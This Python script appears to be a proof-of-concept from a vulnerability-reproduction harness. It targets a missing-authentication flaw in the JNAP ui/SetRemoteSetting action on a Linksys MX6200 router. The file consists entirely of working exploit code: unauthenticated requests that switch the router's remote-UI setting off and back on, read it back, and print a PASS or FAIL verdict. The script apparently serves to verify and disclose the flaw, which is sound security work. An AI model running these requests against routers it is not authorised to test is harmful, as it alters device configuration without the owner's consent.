#!/usr/bin/env python3
# Protocol: last stdout line is "REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>" printed by _common.finish().
"""VULN-ui-setremotesetting-noauth - JNAP ui/SetRemoteSetting has no auth
requirement on Linksys MX6200 1.0.14.216738 (same class as CVE-2026-127275 on
EA8100, ui_server.lua SetRemoteSetting / SetUnsecuredWiFiWarning).

An unauthenticated caller can flip the persisted remote-UI switch both ways
(syscfg ui::remote_disabled); ui/GetRemoteSetting reflects the change over the
wire.  Control shows that an auth-required action (nodes/setup/
GetSimpleWiFiSettings) still returns _ErrorUnauthorized without credentials.
"""
import argparse
import sys

from _common import Checks, finish, jnap, nonce, parse_target


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port (80 port)")
    args = ap.parse_args()
    scheme, host, port = parse_target(args.target, "http")
    print(f"target={args.target} host={host} http={port} nonce={nonce()}")

    checks = Checks()

    st, j, _ = jnap(host, port, "nodes/setup/GetSimpleWiFiSettings", {}, creds=None)
    checks.add("control: auth-required GetSimpleWiFiSettings without credentials -> _ErrorUnauthorized",
               (j or {}).get("result") == "_ErrorUnauthorized",
               f"result={(j or {}).get('result')}")

    st, j, _ = jnap(host, port, "ui/SetRemoteSetting", {"isEnabled": False}, creds=None)
    checks.add("trigger 1: unauth ui/SetRemoteSetting isEnabled=false -> OK",
               (j or {}).get("result") == "OK", f"result={(j or {}).get('result')}")

    st, j, _ = jnap(host, port, "ui/GetRemoteSetting", {}, creds=None)
    off = ((j or {}).get("output") or {}).get("isEnabled")
    checks.add("read 1: unauth ui/GetRemoteSetting -> isEnabled=false",
               (j or {}).get("result") == "OK" and off is False,
               f"isEnabled={off}")

    st, j, _ = jnap(host, port, "ui/SetRemoteSetting", {"isEnabled": True}, creds=None)
    checks.add("trigger 2: unauth ui/SetRemoteSetting isEnabled=true -> OK",
               (j or {}).get("result") == "OK", f"result={(j or {}).get('result')}")

    st, j, _ = jnap(host, port, "ui/GetRemoteSetting", {}, creds=None)
    on = ((j or {}).get("output") or {}).get("isEnabled")
    checks.add("read 2: unauth ui/GetRemoteSetting -> isEnabled=true",
               (j or {}).get("result") == "OK" and on is True,
               f"isEnabled={on}")

    if checks.all_ok:
        finish("PASS",
               "unauthenticated ui/SetRemoteSetting toggled the remote-UI switch both ways: "
               "isEnabled=false then true read back from ui/GetRemoteSetting; "
               "auth-required GetSimpleWiFiSettings stayed _ErrorUnauthorized")
    finish("FAIL", "failed: " + ",".join(i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        sys.exit(main() or 0)
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        finish("FAIL", f"PoC exception: {type(e).__name__}: {e}")
